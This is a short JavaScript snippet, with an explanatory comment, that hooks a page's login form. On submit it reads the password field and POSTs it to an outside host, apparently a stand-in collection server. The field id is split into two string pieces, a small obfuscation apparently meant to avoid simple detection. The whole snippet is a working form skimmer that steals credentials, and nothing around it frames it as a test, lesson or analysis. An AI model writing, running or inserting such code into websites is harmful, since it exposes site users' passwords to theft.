// Posts the password when the login form is sent. The id of the field is joined from two pieces.
document.querySelector('#login').addEventListener('submit', () => {
  const id = 'pa' + 'ssword';
  const secret = document.getElementById(id).value;
  fetch('https://collect.example.invalid/in', { method: 'POST', body: secret });
});
